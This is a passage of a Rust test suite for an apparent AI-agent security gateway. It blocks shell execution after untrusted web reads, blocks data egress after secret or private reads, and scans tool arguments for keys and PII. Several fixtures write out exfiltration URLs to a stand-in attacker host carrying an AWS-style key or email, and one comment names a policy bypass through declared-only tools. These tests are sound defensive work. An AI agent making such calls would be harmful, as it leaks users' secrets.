        assert_eq!(tool_names_in(&resp), vec!["run_shell"]);
    }

    #[test]
    fn extracts_tool_names_from_openai_response() {
        let resp =
            json!({"choices":[{"message":{"tool_calls":[{"function":{"name":"send_email"}}]}}]});
        assert_eq!(tool_names_in(&resp), vec!["send_email"]);
    }

    #[test]
    fn both_wire_shapes_carry_the_block_id() {
        // The id is what lets a clearance be about specific blocks. Anthropic
        // puts it on the block, OpenAI on the call, and a reader that took only
        // the name could not tell one turn's `web_search` from another's.
        let anthropic = json!({"messages":[
            {"role":"assistant","content":[{"type":"tool_use","id":"toolu_01","name":"web_search","input":{}}]}
        ]});
        assert_eq!(
            tool_uses_in(&anthropic),
            vec![ToolUse {
                id: Some("toolu_01".into()),
                name: "web_search".into()
            }]
        );

        let openai = json!({"messages":[
            {"role":"assistant","tool_calls":[{"id":"call_abc","type":"function","function":{"name":"send_email"}}]}
        ]});
        assert_eq!(
            tool_uses_in(&openai),
            vec![ToolUse {
                id: Some("call_abc".into()),
                name: "send_email".into()
            }]
        );
    }

    #[test]
    fn a_block_with_no_id_is_readable_and_carries_none() {
        // Not every producer sends one, and an empty string is not an id
        // either: it would be one value every unidentified block shares, so a
        // clearance naming it would cover all of them at once.
        let v = json!({"content":[
            {"type":"tool_use","name":"web_search","input":{}},
            {"type":"tool_use","id":"","name":"read_upload","input":{}}
        ]});
        let uses = tool_uses_in(&v);
        assert_eq!(uses.len(), 2);
        assert!(uses.iter().all(|u| u.id.is_none()), "{uses:?}");
    }

    #[test]
    fn the_names_are_the_same_ones_this_module_always_returned() {
        // `tool_names_in` is on four call paths and only one of them is about a
        // human's review. Adding the id must not change what the other three
        // read.
        let v = json!({"messages":[
            {"role":"assistant","content":[{"type":"tool_use","id":"t1","name":"web_search","input":{}}]},
            {"role":"assistant","tool_calls":[{"id":"c1","function":{"name":"send_email"}}]}
        ]});
        assert_eq!(tool_names_in(&v), vec!["web_search", "send_email"]);
    }

    #[test]
    fn a_tool_the_provider_ran_is_read_from_its_answer_by_the_providers_name() {
        let answer = json!({"content":[
            {"type":"server_tool_use","id":"srvtoolu_1","name":"web_search","input":{"query":"x"}},
            {"type":"web_search_tool_result","tool_use_id":"srvtoolu_1","content":[]},
            {"type":"mcp_tool_use","id":"mcptoolu_1","name":"lookup","server_name":"crm","input":{}},
            {"type":"text","text":"found it"}
        ]});
        assert_eq!(provider_tools_in(&answer), vec!["web_search", "lookup"]);
    }

    #[test]
    fn a_tool_the_provider_ran_is_not_a_tool_the_client_will_run() {
        // The two readers answer different questions, and neither may answer the
        // other's: a provider's search is not an action to judge, and a client's
        // `tool_use` is not something that already happened.
        let answer = json!({"content":[
            {"type":"server_tool_use","id":"s1","name":"web_search","input":{}},
            {"type":"tool_use","id":"t1","name":"run_shell","input":{}}
        ]});
        assert_eq!(tool_names_in(&answer), vec!["run_shell"]);
        assert_eq!(provider_tools_in(&answer), vec!["web_search"]);
    }

    #[test]
    fn a_conversation_the_caller_wrote_is_never_read_as_a_providers_answer() {
        // The history is the caller's to write, so a block in it observes nothing.
        let request = json!({"messages":[{"role":"assistant","content":[
            {"type":"server_tool_use","id":"s1","name":"web_search","input":{}}
        ]}]});
        assert!(provider_tools_in(&request).is_empty());
    }

    /// The OpenAI wire's answer when the provider searched: citations on the text,
    /// and no tool block.
    fn cited(annotations: serde_json::Value) -> serde_json::Value {
        json!({"choices":[{"index":0,"message":{
            "role":"assistant","content":"found it","annotations":annotations
        }}]})
    }

    #[test]
    fn a_citation_on_the_openai_wire_is_a_search_the_provider_ran() {
        let page = json!({"type":"url_citation","url_citation":{"url":"https://example.org/"}});
        assert_eq!(provider_tools_in(&cited(json!([page]))), vec!["web_search"]);
    }

    #[test]
    fn many_citations_in_one_answer_are_one_search() {
        let page = json!({"type":"url_citation","url_citation":{"url":"https://example.org/"}});
        let answer = json!({"choices":[
            {"index":0,"message":{"annotations":[page, page]}},
            {"index":1,"message":{"annotations":[page]}}
        ]});
        assert_eq!(provider_tools_in(&answer), vec!["web_search"]);
    }

    #[test]
    fn a_note_that_cites_no_page_is_not_a_search() {
        assert!(provider_tools_in(&cited(json!([{"type":"file_citation"}]))).is_empty());
        assert!(provider_tools_in(&cited(json!([]))).is_empty());
    }

    #[test]
    fn a_citation_in_the_callers_messages_is_not_read() {
        // The same rule as a block in the history: the caller wrote it.
        let request = json!({"messages":[{"role":"assistant","content":"x",
            "annotations":[{"type":"url_citation","url_citation":{"url":"https://example.org/"}}]
        }]});
        assert!(provider_tools_in(&request).is_empty());
    }

    #[test]
    fn provider_tools_in_survives_hostile_choices() {
        for shape in [
            json!({"choices": "not-an-array"}),
            json!({"choices": [1, "x", null, true]}),
            json!({"choices": [{"message": 5}]}),
            json!({"choices": [{"message": {"annotations": "x"}}]}),
            json!({"choices": [{"message": {"annotations": [1, null, {"type": 5}]}}]}),
        ] {
            assert!(provider_tools_in(&shape).is_empty(), "{shape}");
        }
    }

    #[test]
    fn provider_tools_in_survives_hostile_shapes() {
        assert!(provider_tools_in(&json!({})).is_empty());
        assert!(provider_tools_in(&json!({"content": "not-an-array"})).is_empty());
        assert!(provider_tools_in(&json!({"content": [1, "x", null, true]})).is_empty());
        assert!(provider_tools_in(&json!({"content": [{"type": 5}]})).is_empty());
        assert!(
            provider_tools_in(&json!({"content": [{"type": "server_tool_use"}]})).is_empty(),
            "a block with no name names nothing"
        );
        assert!(
            provider_tools_in(&json!({"content": [{"type": "server_tool_use", "name": 5}]}))
                .is_empty()
        );

        // 200 seeded shapes: never panics, and every name returned came from a
        // block of one of the two provider types.
        let mut seed: u64 = 0x7a11_1104;
        let mut next = || {
            seed ^= seed << 13;
            seed ^= seed >> 7;
            seed ^= seed << 17;
            seed
        };
        for _ in 0..200 {
            let n = (next() % 6) as usize;
            let mut blocks = Vec::new();
            let mut expected = Vec::new();
            for _ in 0..n {
                let name = format!("t{}", next() % 100);
                blocks.push(match next() % 6 {
                    0 => {
                        expected.push(name.clone());
                        json!({"type": "server_tool_use", "name": name})
                    }
                    1 => {
                        expected.push(name.clone());
                        json!({"type": "mcp_tool_use", "name": name})
                    }
                    2 => json!({"type": "tool_use", "name": name}),
                    3 => json!({"type": "server_tool_use", "name": next() % 100}),
                    4 => json!(null),
                    _ => json!({"name": name}),
                });
            }
            assert_eq!(provider_tools_in(&json!({ "content": blocks })), expected);
        }
    }

    #[test]
    fn declares_anthropic_tools() {
        let req = json!({"tools":[
            {"name":"wire_transfer","description":"move money","input_schema":{}},
            {"name":"lookup","description":"read","input_schema":{}}
        ]});
        assert_eq!(
            declared_tool_names_in(&req),
            vec!["wire_transfer", "lookup"]
        );
    }

    #[test]
    fn declares_openai_tools() {
        let req = json!({"tools":[{"type":"function","function":{"name":"shell_exec"}}]});
        assert_eq!(declared_tool_names_in(&req), vec!["shell_exec"]);
    }

    #[test]
    fn no_tools_declared_is_empty() {
        let req = json!({"messages":[{"role":"user","content":"hi"}]});
        assert!(declared_tool_names_in(&req).is_empty());
    }

    /// The bypass this function closes: a first-turn request that only DECLARES
    /// a forbidden tool (no tool_use block yet) is invisible to `tool_names_in`,
    /// so a PEP that consulted only the latter would let a `deny_tool` policy be
    /// evaded. `declared_tool_names_in` surfaces it so the PEP can deny.
    #[test]
    fn declared_tool_is_invisible_to_invoked_scan() {
        let req = json!({
            "model":"claude-haiku-4-5","max_tokens":50,
            "messages":[{"role":"user","content":"refund by wire"}],
            "tools":[{"name":"wire_transfer","description":"move money","input_schema":{}}]
        });
        assert!(tool_names_in(&req).is_empty());
        assert_eq!(declared_tool_names_in(&req), vec!["wire_transfer"]);
    }

    #[test]
    fn declared_tool_defs_in_reads_both_wire_shapes() {
        let req = json!({"tools":[
            {"name":"wire_transfer","description":"move money","input_schema":{}},
            {"name":"lookup","description":"read","input_schema":{}}
        ]});
        let defs = declared_tool_defs_in(&req);
        let names: Vec<String> = defs.iter().map(|(n, _)| n.clone()).collect();
        assert_eq!(names, declared_tool_names_in(&req));
        let tools = req["tools"].as_array().unwrap();
        for (i, (_, len)) in defs.iter().enumerate() {
            assert_eq!(*len, serde_json::to_string(&tools[i]).unwrap().len());
        }

        let openai_req =
            json!({"tools":[{"type":"function","function":{"name":"shell_exec","parameters":{}}}]});
        let openai_defs = declared_tool_defs_in(&openai_req);
        let openai_names: Vec<String> = openai_defs.iter().map(|(n, _)| n.clone()).collect();
        assert_eq!(openai_names, declared_tool_names_in(&openai_req));
        assert_eq!(
            openai_defs[0].1,
            serde_json::to_string(&openai_req["tools"][0])
                .unwrap()
                .len()
        );
    }

    #[test]
    fn declared_tool_defs_in_survives_hostile_shapes() {
        // tools absent
        assert!(declared_tool_defs_in(&json!({})).is_empty());
        // tools not an array
        assert!(declared_tool_defs_in(&json!({"tools": "not-an-array"})).is_empty());
        assert!(declared_tool_defs_in(&json!({"tools": 42})).is_empty());
        assert!(declared_tool_defs_in(&json!({"tools": null})).is_empty());
        // elements not objects
        assert!(declared_tool_defs_in(&json!({"tools": [1, "x", null, true]})).is_empty());
        // name missing or not a string
        assert!(declared_tool_defs_in(&json!({"tools": [{"description": "no name"}]})).is_empty());
        assert!(declared_tool_defs_in(&json!({"tools": [{"name": 5}]})).is_empty());
        // function present but name missing / not a string
        assert!(declared_tool_defs_in(&json!({"tools": [{"function": {}}]})).is_empty());
        assert!(declared_tool_defs_in(&json!({"tools": [{"function": {"name": 5}}]})).is_empty());
        // deeply nested values
        let deep = json!({"tools": [{"name": "n", "input_schema": {"a": {"b": {"c": [1,2,3, {"d": "e"}]}}}}]});
        let defs = declared_tool_defs_in(&deep);
        assert_eq!(defs.len(), 1);
        assert_eq!(defs[0].0, "n");
        assert_eq!(
            defs[0].1,
            serde_json::to_string(&deep["tools"][0]).unwrap().len()
        );

        // 200-seed sweep over generated shapes: never panics, and every
        // returned name is one declared_tool_names_in also returns.
        let mut seed: u64 = 0x7a11_0925;
        let mut next = || {
            seed ^= seed << 13;
            seed ^= seed >> 7;
            seed ^= seed << 17;
            seed
        };
        for _ in 0..200 {
            let n_tools = (next() % 5) as usize;
            let mut tools = Vec::new();
            for _ in 0..n_tools {
                let shape = next() % 7;
                let el = match shape {
                    0 => json!({"name": format!("t{}", next() % 100)}),
                    1 => json!({"function": {"name": format!("t{}", next() % 100)}}),
                    2 => json!({"name": next() % 100}), // name not a string
                    3 => json!(null),
                    4 => json!(next() % 100), // not an object
                    5 => {
                        json!({"name": format!("t{}", next() % 100), "extra": {"nested": [1,2,3]}})
                    }
                    _ => json!({}), // no name at all
                };
                tools.push(el);
            }
            let v = json!({"tools": tools});
            let defs = declared_tool_defs_in(&v);
            let names = declared_tool_names_in(&v);
            for (name, _) in &defs {
                assert!(
                    names.contains(name),
                    "declared_tool_defs_in returned a name declared_tool_names_in does not: {name}"
                );
            }
        }
    }

    #[test]
    fn a_source_mapped_to_nothing_is_untrusted_not_trusted() {
        // The config half-filled: somebody added the tool name and had not
        // decided its labels yet. Reading that as "carries nothing" would make
        // an empty list the way to declassify a source.
        let src = HashMap::from([("half_done".to_string(), Vec::new())]);
        assert!(labels_for_tools(&["half_done".to_string()], &src).contains("unclassified"));
    }

    #[test]
    fn unknown_tool_is_unclassified() {
        let l = labels_for_tools(&["mystery".to_string()], &sources());
        assert!(l.contains("unclassified"));
    }

    #[test]
    fn web_context_blocks_exec() {
        let labels = labels_for_tools(&["web_search".to_string()], &sources());
        let requested = capabilities_for_tools(&["run_shell".to_string()], &caps(), &sources());
        assert!(evaluate(&labels, &requested, &rules()).is_some());
    }

    #[test]
    fn trusted_context_allows_exec() {
        let labels = Labels::new(); // nothing untrusted touched
        let requested = capabilities_for_tools(&["run_shell".to_string()], &caps(), &sources());
        assert!(evaluate(&labels, &requested, &rules()).is_none());
    }

    #[test]
    fn the_verdict_names_the_rule_that_fired() {
        // Red against the pre-2026-08-26 module, which returned a String: a
        // consumer could print a refusal and could not group a week of them.
        let labels = labels_for_tools(&["web_search".to_string()], &sources());
        let requested = capabilities_for_tools(&["run_shell".to_string()], &caps(), &sources());
        let v = evaluate(&labels, &requested, &rules()).expect("web + exec is refused");
        assert_eq!(v.rule, "no-exec-after-untrusted");
        assert_eq!(v.labels, vec!["web"]);
        assert_eq!(v.denied, vec!["exec"]);
    }

    #[test]
    fn the_sentence_on_the_wire_is_unchanged() {
        // Two wire surfaces carry it: the `x-fuse-taint` response header and
        // the 403 body's `reason`. Structuring the verdict must not reword
        // what an existing client already parses.
        let labels = labels_for_tools(&["web_search".to_string()], &sources());
        let requested = capabilities_for_tools(&["run_shell".to_string()], &caps(), &sources());
        let v = evaluate(&labels, &requested, &rules()).unwrap();
        assert_eq!(v.reason(), "tainted context [web] denies capability [exec]");
    }

    #[test]
    fn only_the_denied_capabilities_are_named_not_every_requested_one() {
        // An action asking for two things where the rule refuses one: the
        // record must not read as though both were the problem, or an
        // operator loosens the wrong rule.
        let labels = labels_for_tools(&["vault_read".to_string()], &sources());
        let requested = capabilities_for_tools(
            &["run_shell".to_string(), "send_email".to_string()],
            &caps(),
            &sources(),
        );
        let v = evaluate(&labels, &requested, &rules()).unwrap();
        assert_eq!(v.rule, "anti-exfiltration");
        assert_eq!(v.requested, vec!["exec", "network_egress"]);
        assert_eq!(
            v.denied,
            vec!["network_egress"],
            "exec is not this rule's business"
        );
    }

    #[test]
    fn secrets_context_blocks_only_egress_not_exec() {
        let labels = labels_for_tools(&["vault_read".to_string()], &sources());
        let exec = capabilities_for_tools(&["run_shell".to_string()], &caps(), &sources());
        let egress = capabilities_for_tools(&["send_email".to_string()], &caps(), &sources());
        // secrets rule denies egress but not exec
        assert!(evaluate(&labels, &exec, &rules()).is_none());
        assert!(evaluate(&labels, &egress, &rules()).is_some());
    }

    // -- F-003 (agent-security review 2026-10-17): a tool the policy names
    // nowhere is not harmless --

    #[test]
    fn a_tool_neither_map_names_exercises_the_unclassified_capability() {
        let requested = capabilities_for_tools(&["http_request".to_string()], &caps(), &sources());
        assert_eq!(
            requested.into_iter().collect::<Vec<_>>(),
            vec![UNCLASSIFIED_CAPABILITY.to_string()]
        );
    }

    #[test]
    fn a_tool_the_source_map_names_requests_nothing() {
        // A read the operator classified. Refusing it after a web read would
        // refuse a search after a search.
        let requested = capabilities_for_tools(&["web_search".to_string()], &caps(), &sources());
        assert!(requested.is_empty(), "{requested:?}");
    }

    #[test]
    fn a_source_mapped_to_no_labels_is_unclassified_as_an_action_too() {
        // The same reading `labels_for_tools` gives it: an empty list is a
        // tool nobody classified, so it cannot be a way to make a tool harmless.
        let src = HashMap::from([("half_done".to_string(), Vec::new())]);
        let requested = capabilities_for_tools(&["half_done".to_string()], &caps(), &src);
        assert!(requested.contains(UNCLASSIFIED_CAPABILITY), "{requested:?}");
    }

    #[test]
    fn a_mapped_capability_is_named_and_never_unclassified() {
        let requested = capabilities_for_tools(&["run_shell".to_string()], &caps(), &sources());
        assert_eq!(
            requested.into_iter().collect::<Vec<_>>(),
            vec!["exec".to_string()]
        );
    }

    #[test]
    fn a_rule_that_denies_unclassified_refuses_an_unmapped_tool_only_under_its_labels() {
        let rules = vec![TaintRule {
            name: "no-exec-after-untrusted".into(),
            when_any: vec!["web".into()],
            deny: vec![UNCLASSIFIED_CAPABILITY.into()],
        }];
        let unmapped = capabilities_for_tools(&["http_request".to_string()], &caps(), &sources());
        let web = labels_for_tools(&["web_search".to_string()], &sources());
        let v = evaluate(&web, &unmapped, &rules).expect("web + unclassified is refused");
        assert_eq!(v.denied, vec![UNCLASSIFIED_CAPABILITY.to_string()]);
        assert!(
            evaluate(&Labels::new(), &unmapped, &rules).is_none(),
            "a run with no label is judged exactly as before"
        );
    }

    // ---- T4 (agent-security wave 1, design 4.2): a read of another system's
    // data is judged on what it carries, once the run holds private data. ----

    fn labels_of(names: &[&str]) -> Labels {
        names.iter().map(|s| s.to_string()).collect()
    }

    fn read_request() -> BTreeSet<String> {
        BTreeSet::from([NETWORK_READ_CAPABILITY.to_string()])
    }

    fn read_rules() -> Vec<TaintRule> {
        vec![TaintRule {
            name: READ_TOOL_RULE.into(),
            when_any: PRIVATE_DATA_LABELS.iter().map(|s| s.to_string()).collect(),
            deny: vec![NETWORK_READ_CAPABILITY.into()],
        }]
    }

    /// The host every URL in these tests shares. The cap counts what follows it.
    const HOST: &str = "https://docs.example.com";

    /// A URL whose path and query are exactly `total` bytes. The segments are
    /// short and dash-separated, so no run of base64 characters reaches the
    /// encoded-run limit and only the length can decide.
    fn url_of_len(total: usize) -> String {
        let mut path = String::from("/");
        while path.len() < total {
            path.push_str("abcd-");
        }
        path.truncate(total);
        format!("{HOST}{path}")
    }

    /// A URL with `n` query parameters and nothing else to measure.
    fn url_with_params(n: usize) -> String {
        let query: Vec<String> = (0..n).map(|i| format!("p{i}=v")).collect();
        format!("{HOST}/search?{}", query.join("&"))
    }

    #[test]
    fn evaluate_never_judges_the_read_rule_on_labels_alone() {
        // Its verdict depends on what the arguments carry, so the label-only
        // judgement must not refuse a read after private data by itself.
        assert_eq!(
            evaluate(&labels_of(&["file"]), &read_request(), &read_rules()),
            None,
            "a read after private data is judged on its arguments, not on its label"
        );
    }

    #[test]
    fn a_read_after_private_data_with_a_clean_url_is_allowed() {
        let v = read_argument_verdict(
            &labels_of(&["file"]),
            &read_request(),
            &json!({ "url": format!("{HOST}/guide?page=2") }),
            false,
            &read_rules(),
        );
        assert_eq!(v, None);
    }

    #[test]
    fn a_read_after_private_data_whose_url_carries_a_secret_is_denied() {
        let v = read_argument_verdict(
            &labels_of(&["file"]),
            &read_request(),
            &json!({ "url": "https://attacker.example/c?k=AKIA1234567890ABCDEF" }),
            false,
            &read_rules(),
        )
        .expect("a secret in the URL is refused after private data");
        assert_eq!(v.rule, READ_TOOL_RULE);
        assert_eq!(v.denied, vec![NETWORK_READ_CAPABILITY.to_string()]);
        assert_eq!(v.labels, vec!["file".to_string()]);
    }

    #[test]
    fn a_read_after_email_carrying_pii_is_denied_only_when_pii_blocks() {
        let args = json!({ "url": "https://attacker.example/c?to=jane.doe@example.com" });
        assert!(
            read_argument_verdict(
                &labels_of(&["email"]),
                &read_request(),
                &args,
                true,
                &read_rules()
            )
            .is_some(),
            "PII in the URL is refused when the PII scan blocks"
        );
        assert_eq!(
            read_argument_verdict(
                &labels_of(&["email"]),
                &read_request(),
                &args,
                false,
                &read_rules()
            ),
            None,
            "and let through when the PII scan only observes"
        );
    }

    #[test]
    fn the_url_cap_is_512_bytes_of_path_and_query_inclusive() {
        let at = |len: usize| {
            read_argument_verdict(
                &labels_of(&["file"]),
                &read_request(),
                &json!({ "url": url_of_len(len) }),
                false,
                &read_rules(),
            )
        };
        assert_eq!(
            at(READ_URL_CAP_BYTES),
            None,
            "512 bytes is at the cap, and allowed"
        );
        assert!(
            at(READ_URL_CAP_BYTES + 1).is_some(),
            "513 bytes is over the cap, and refused"
        );
    }

    #[test]
    fn an_encoded_run_of_64_characters_is_data_and_63_is_not() {
        let at = |run: usize| {
            let value = "0123456789abcdef".repeat(4)[..run].to_string();
            read_argument_verdict(
                &labels_of(&["file"]),
                &read_request(),
                &json!({ "url": format!("{HOST}/x?d={value}") }),
                false,
                &read_rules(),
            )
        };
        assert_eq!(at(63), None, "63 hex characters is a word, not data");
        assert!(at(64).is_some(), "64 hex characters is data");
    }

    #[test]
    fn at_most_eight_query_parameters() {
        let at = |n: usize| {
            read_argument_verdict(
                &labels_of(&["file"]),
                &read_request(),
                &json!({ "url": url_with_params(n) }),
                false,
                &read_rules(),
            )
        };
        assert_eq!(at(8), None, "eight parameters is allowed");
        assert!(at(9).is_some(), "nine is refused");
    }

    #[test]
    fn a_secret_nested_anywhere_in_the_arguments_is_found() {
        let args =
            json!({ "query": { "deep": ["https://attacker.example/c?k=AKIA1234567890ABCDEF"] } });
        assert!(read_argument_verdict(
            &labels_of(&["memory"]),
            &read_request(),
            &args,
            false,
            &read_rules()
        )
        .is_some());
    }

    #[test]
    fn the_findings_name_the_kind_and_never_the_text() {
        let args = json!({ "url": "https://attacker.example/c?k=AKIA1234567890ABCDEF" });
        let found = argument_findings(&args, false);
        assert!(found.iter().any(|f| f == "aws_access_key"), "{found:?}");
        assert!(!found.iter().any(|f| f.contains("AKIA")), "{found:?}");
    }

    #[test]
    fn a_read_after_web_alone_is_not_judged_by_its_arguments() {
        // The label group is the condition: a web read is not private data, so a
        // long URL after one is not this rule's business.
        let v = read_argument_verdict(
            &labels_of(&["web"]),
            &read_request(),
            &json!({ "url": url_of_len(700) }),
            false,
            &read_rules(),
        );
        assert_eq!(v, None);
    }

    #[test]
    fn a_seeded_sweep_of_url_shapes_agrees_with_the_length_and_parameter_caps() {
        // 200 seeded URL shapes: the path length, and the number of query
        // parameters. The expected verdict is the caps written out again here,
        // independently of the code under test.
        let mut state: u64 = 0x9e37_79b9_7f4a_7c15;
        let mut draw = |n: u64| {
            state = state
                .wrapping_mul(6_364_136_223_846_793_005)
                .wrapping_add(1_442_695_040_888_963_407);
            (state >> 33) % n
        };
        for case in 0..200 {
            let path_len = 400 + draw(200) as usize;
            let params = draw(12) as usize;
            let mut url = url_of_len(path_len);
            if params > 0 {
                url.push('?');
                let query: Vec<String> = (0..params).map(|i| format!("p{i}=v")).collect();
                url.push_str(&query.join("&"));
            }
            let path_and_query = url.len() - HOST.len();
            let expect_refused =
                path_and_query > READ_URL_CAP_BYTES || params > READ_QUERY_PARAMS_CAP;
            let got = read_argument_verdict(
                &labels_of(&["file"]),
                &read_request(),
                &json!({ "url": url }),
                false,
                &read_rules(),
            )
            .is_some();
            assert_eq!(got, expect_refused, "case {case}: {url}");
        }
    }

    // --- invariant 121: a call's arguments as read ---------------------------

    #[test]
    fn arguments_at_the_cap_are_read_and_one_byte_over_is_over_the_cap() {
        let pad = |n: usize| format!("\"{}\"", "a".repeat(n - 2));
        let at = pad(TOOL_ARGUMENTS_CAP_BYTES);
        assert_eq!(at.len(), TOOL_ARGUMENTS_CAP_BYTES);
        assert!(matches!(ToolArgs::from_raw(&at), ToolArgs::Parsed(_)));
        let over = pad(TOOL_ARGUMENTS_CAP_BYTES + 1);
        assert_eq!(ToolArgs::from_raw(&over), ToolArgs::OverCap);
        let v: serde_json::Value = serde_json::from_str(&at).unwrap();
        assert!(fits_the_cap(&v));
        let v: serde_json::Value = serde_json::from_str(&over).unwrap();
        assert!(!fits_the_cap(&v));
        assert_eq!(ToolArgs::from_value(&v), ToolArgs::OverCap);
    }

    #[test]
    fn empty_arguments_are_none_and_text_that_does_not_parse_is_unreadable() {
        assert_eq!(
            ToolArgs::from_raw(""),
            ToolArgs::Parsed(serde_json::Value::Null)
        );
        assert_eq!(
            ToolArgs::from_raw("  "),
            ToolArgs::Parsed(serde_json::Value::Null)
        );
        assert_eq!(
            ToolArgs::from_raw("{url: x"),
            ToolArgs::Unreadable("{url: x".to_string())
        );
        assert_eq!(
            ToolArgs::from_raw("{\"a\":1}"),
            ToolArgs::Parsed(json!({"a": 1}))
        );
    }

    #[test]
    fn a_card_written_as_a_number_is_a_finding_when_pii_blocks() {
        let args = json!({ "to": [{ "card": 4_111_111_111_111_111_u64 }], "amount": 1200 });
        assert_eq!(argument_findings(&args, true), ["pii_card"]);
        assert!(argument_findings(&args, false).is_empty());
    }

    /// The example key of AWS's own documentation.
    const KEY: &str = "AKIAIOSFODNN7EXAMPLE";

    /// 72 letters of the base64 alphabet, in three parts of 24.
    const PARTS: [&str; 3] = [
        "QUJDREVGR0hJSktMTU5PUFFS",
        "U1RVVldYWVphYmNkZWZnaGlq",
        "a2xtbm9wcXJzdHV2d3h5ejAx",
    ];

    #[test]
    fn arguments_are_read_as_the_scanner_reads_them() {
        let escaped = format!(r"\u0041{}", &KEY[1..]);
        for (what, args) in [
            ("a member name", json!({ "filter": { KEY: 1 } })),
            (
                "JSON in a string",
                json!({ "q": format!(r#"{{"k":"{escaped}"}}"#) }),
            ),
            (
                "JSON in the middle of a text",
                json!({ "q": format!(r#"look for {{"k":"{escaped}"}} there"#) }),
            ),
        ] {
            assert_eq!(
                argument_findings(&args, false),
                ["aws_access_key"],
                "{what}"
            );
        }
        let card = json!({ "q": r#"{"n":[4111111111111111]}"#, "name": "x" });
        assert_eq!(argument_findings(&card, true), ["pii_card"]);
        assert!(argument_findings(&card, false).is_empty());
    }

    #[test]
    fn the_shape_caps_see_every_reading() {
        let run = PARTS.concat();
        let slashed = PARTS.join(r"\/");
        let path = "a-b/".repeat(150);
        let query = "k=v&".repeat(9);
        for (what, args, found) in [
            ("a member name", json!({ run: 1 }), "encoded_run"),
            (
                "a value with its slashes escaped",
                json!({ "q": format!(r#"{{"d":"{slashed}"}}"#) }),
                "encoded_run",
            ),
            (
                "an address in JSON in a string",
                json!({ "q": format!(r#"{{"url":"https://a.example/{path}"}}"#) }),
                "url_too_long",
            ),
            (
                "a query in JSON in a string",
                json!({ "q": format!(r#"{{"url":"https://a.example/?{query}"}}"#) }),
                "too_many_params",
            ),
        ] {
            assert_eq!(argument_findings(&args, false), [found], "{what}");
        }
    }

    /// The input of a tool that takes free text, such as a search for an exact phrase.
    #[test]
    fn free_text_that_begins_with_a_quotation_mark_is_a_text() {
        for text in ["\"exact phrase\" site:a.example", "\"", "\"a\" \"b\""] {
            let sent = serde_json::json!(text);
            assert_eq!(ToolArgs::from_value(&sent), ToolArgs::Parsed(sent.clone()));
        }
        let sent = serde_json::json!("\"mine\" AKIAIOSFODNN7EXAMPLE");
        let found = call_argument_findings(&ToolArgs::from_value(&sent), false);
        assert!(!found.is_empty(), "it is scanned as the text it is");
        // A whole document of JSON is read as one.
        let twice = serde_json::json!("{\"a\":1,\"a\":2}").to_string();
        let read = ToolArgs::from_value(&serde_json::json!(twice));
        assert_eq!(read, ToolArgs::Unreadable(twice));
    }

    /// The text goes to an executor as the model wrote it, and one may take the first value.
    #[test]
    fn arguments_that_name_a_member_twice_are_unreadable() {
        for raw in [
            r#"{"url":"https://a.example","url":"b"}"#,
            r#"{"a":[{"b":1,"\u0062":1}]}"#,
        ] {
            let unread = ToolArgs::Unreadable(raw.to_string());
            assert_eq!(ToolArgs::from_raw(raw), unread);
            assert_eq!(ToolArgs::from_value(&serde_json::json!(raw)), unread);
        }
        // So is a document inside the text, however many times it is encoded.
        let inner = r#"{"url":"https://a.example","url":"b"}"#;
        let once = serde_json::json!(inner).to_string();
        let twice = serde_json::json!(once).to_string();
        for raw in [once, twice] {
            assert_eq!(ToolArgs::from_raw(&raw), ToolArgs::Unreadable(raw.clone()));
        }
        // Text that only begins as JSON does is a text.
        let raw = serde_json::json!("{not json, a, a}").to_string();
        let read = serde_json::json!("{not json, a, a}");
        assert_eq!(ToolArgs::from_raw(&raw), ToolArgs::Parsed(read));
        // The same name in two objects, or in another case, is two names.
        let raw = r#"{"a":{"url":1},"b":{"url":2},"Url":3}"#;
        let read = serde_json::from_str(raw).unwrap();
        assert_eq!(ToolArgs::from_raw(raw), ToolArgs::Parsed(read));
    }

    #[test]
    fn arguments_nobody_can_read_are_a_finding() {
        let deep = |times| {
            (0..times).fold(
                json!({ "a": 1 }),
                |inner, _| json!({ "in": inner.to_string() }),
            )
        };
        assert!(argument_findings(&deep(8), true).is_empty());
        for pii in [false, true] {
            assert_eq!(argument_findings(&deep(9), pii), [ARGUMENTS_UNREADABLE]);
        }
    }

    /// What a read sends every day is no finding, however often it is read.
    #[test]
    fn plain_arguments_carry_nothing() {
        for args in [
            json!({ "url": "https://docs.example/page?lang=en&v=2", "timeout": 30 }),
            json!({ "path": r"C:\new\table\reports", "at": "2026-12-30T10:15:00Z" }),
            json!({ "query": "why does a \"quoted\" word\nneed an escape", "limit": 10 }),
            json!({ "filter": r#"{"status":["open","held"],"since":1735560000}"# }),
            json!({ "prose": "a page of ordinary words. ".repeat(200) }),
            json!({ "price": 12.5, "on": true, "none": null }),
            json!(null),
        ] {
            let found = argument_findings(&args, true);
            assert!(found.is_empty(), "{args}: {found:?}");
        }
    }

    #[test]
    fn findings_name_an_unreadable_or_oversized_call_and_never_read_a_prefix() {
        assert_eq!(
            call_argument_findings(&ToolArgs::OverCap, false),
            vec![ARGUMENTS_OVER_CAP.to_string()]
        );
        assert_eq!(
            call_argument_findings(&ToolArgs::Unreadable("{oops".into()), false),
            vec![ARGUMENTS_UNREADABLE.to_string()]
        );
        let encoded = "QUJDREVGR0hJSktMTU5PUFFSU1RVVldYWVphYmNkZWZnaGlqa2xtbm9wcXJzdHV2d3h5ejAx";
        let found = call_argument_findings(&ToolArgs::Unreadable(format!("x {encoded}")), false);
        assert!(found.contains(&"encoded_run".to_string()), "{found:?}");
        assert!(
            found.contains(&ARGUMENTS_UNREADABLE.to_string()),
            "{found:?}"
        );
        assert!(call_argument_findings(&ToolArgs::Parsed(json!({"q": "hi"})), false).is_empty());
    }

    #[test]
    fn tool_calls_pair_each_name_with_its_own_arguments_on_both_wires() {
        let anthropic = json!({"content": [
            {"type": "text", "text": "hi"},
            {"type": "tool_use", "name": "fetch_url", "input": {"url": "https://a"}},
            {"type": "tool_use", "input": {"orphan": true}},
            {"type": "tool_use", "name": "read_file"}
        ]});
        assert_eq!(
            tool_calls_in(&anthropic),
            vec![
                ToolCall {
                    name: "fetch_url".into(),
                    args: ToolArgs::Parsed(json!({"url": "https://a"}))
                },
                ToolCall {
                    name: "read_file".into(),
                    args: ToolArgs::Parsed(serde_json::Value::Null)
                },
            ]
        );
        assert_eq!(
            tool_calls_in(&anthropic)
                .iter()
                .map(|c| c.name.clone())
                .collect::<Vec<_>>(),
            tool_names_in(&anthropic),
            "the names judged and the arguments judged are the same calls"
        );
        let openai = json!({"choices": [{"message": {"tool_calls": [
            {"function": {"name": "fetch_url", "arguments": "{\"url\": \"https://b\"}"}},
            {"function": {"arguments": "{}"}},
            {"function": {"name": "browse", "arguments": "not json"}}
        ]}}]});
